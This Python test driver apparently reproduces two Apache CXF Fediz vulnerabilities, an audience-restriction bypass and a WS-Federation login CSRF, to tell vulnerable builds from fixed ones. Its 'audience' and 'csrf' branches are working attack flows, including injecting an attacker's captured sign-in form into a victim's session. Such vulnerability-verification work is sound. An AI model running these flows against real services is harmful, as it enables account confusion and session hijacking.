"""Fediz WS-Federation driver through the MSC Logger proxy, for two Apache CXF Fediz advisories:
  - CVE-2016-4464 (GHSA-qpwj-mvv7-v3m9): AudienceRestriction not matched against audienceUris (1.3.0 -> 1.3.1).
  - CVE-2017-7661 (GHSA-whw7-h25v-9qvx): WS-Federation login CSRF (1.3.1 -> 1.3.2).
Scenarios:
  conforming : a normal login (RP mints wctx, IdP echoes it, the browser posts it back) -> the application.
  audience   : a normal victim-initiated login whose token the IdP restricts to a FOREIGN audience (&aud). A fediz
               that does not match AudienceRestriction against audienceUris still serves the app (W3 fail on wire;
               W4 is the discriminator).
  csrf       : the login CSRF (CVE-2017-7661). The VICTIM starts a sign-in (GET of the protected page -> the RP
               stores a saved context and issues a sign-in request with its own wctx=V); the victim's own token is
               discarded. The ATTACKER's sign-in response (an IdP auto-POST form for 'bob', carrying the attacker's
               own wctx=A), obtained out of band, is then POSTed into the VICTIM's session. The posted state A does
               not match the request/saved state V (W8 fail on the wire; W9 is the discriminator: the pre-fix RP
               serves the attacker identity, the fixed RP rejects because the received state != the saved state).
Usage: driver.py --proxy URL --rp BASE --idp URL --scenario conforming|audience|csrf [--attacker-form FILE] [--foreign-aud AUD]
"""
import html, re, sys, urllib.parse
import requests

a = sys.argv[1:]
def opt(n, d=None): return a[a.index(n) + 1] if n in a else d
PROXY, RP, IDP, SC = opt('--proxy'), opt('--rp'), opt('--idp'), opt('--scenario')
FOREIGN = opt('--foreign-aud', 'urn:evil:other-relying-party')
LOGIN = RP + '/secure/fedservlet'
ACS = RP + '/j_spring_fediz_security_check'
APP = RP + '/secure/user/fedservlet'
s = requests.Session()
s.proxies = {'http': PROXY}
s.trust_env = False


def fields(body):
    return {m.group(1): html.unescape(m.group(2))
            for m in re.finditer(r'name="([^"]+)"[^>]*\bvalue="([^"]*)"', body, re.I | re.S)}


def show(tag, r):
    print('  %-10s %s %s' % (tag, r.status_code, urllib.parse.urlparse(r.url).path))


if SC in ('conforming', 'audience'):
    r = s.get(LOGIN, allow_redirects=False, timeout=30); show('login', r)
    loc = r.headers['Location']
    if SC == 'audience':
        loc = loc + ('&' if '?' in loc else '?') + 'aud=' + urllib.parse.quote(FOREIGN, safe='')
    r = s.get(loc, allow_redirects=False, timeout=30); show('idp', r)   # T1 request, T2 form response
    f = fields(r.text); assert 'wresult' in f, 'no wresult form'
    post = {'wa': f.get('wa', 'wsignin1.0'), 'wresult': f['wresult'], 'wctx': f.get('wctx', '')}
    r = s.post(ACS, data=post, allow_redirects=False, timeout=30); show('acs', r)          # T3
    served = ''
    if r.status_code < 400:
        r = s.get(APP, allow_redirects=False, timeout=30); show('app', r)                  # T4
        served = re.sub(r'\s+', ' ', re.sub(r'<[^>]+>', ' ', r.text))[:120]
    print('outcome:', r.status_code, served)
else:  # csrf
    # victim initiates a sign-in in their own session: the RP stores a saved context and a request state V (T1)
    r = s.get(LOGIN, allow_redirects=False, timeout=30); show('login', r)
    r = s.get(r.headers['Location'], allow_redirects=False, timeout=30); show('idp', r)    # T1 (wctx=V); victim token discarded
    # the attacker's sign-in response (bob, the attacker's own wctx=A) is injected into the victim's session (T3)
    f = fields(open(opt('--attacker-form')).read()); assert 'wresult' in f, 'no attacker wresult'
    post = {'wa': f.get('wa', 'wsignin1.0'), 'wresult': f['wresult'], 'wctx': f.get('wctx', '')}
    r = s.post(ACS, data=post, allow_redirects=False, timeout=30); show('acs', r)          # T3 (wctx=A != V)
    served = ''
    if r.status_code < 400:
        r = s.get(APP, allow_redirects=False, timeout=30); show('app', r)                  # T4
        served = re.sub(r'\s+', ' ', re.sub(r'<[^>]+>', ' ', r.text))[:120]
    print('outcome:', r.status_code, served)
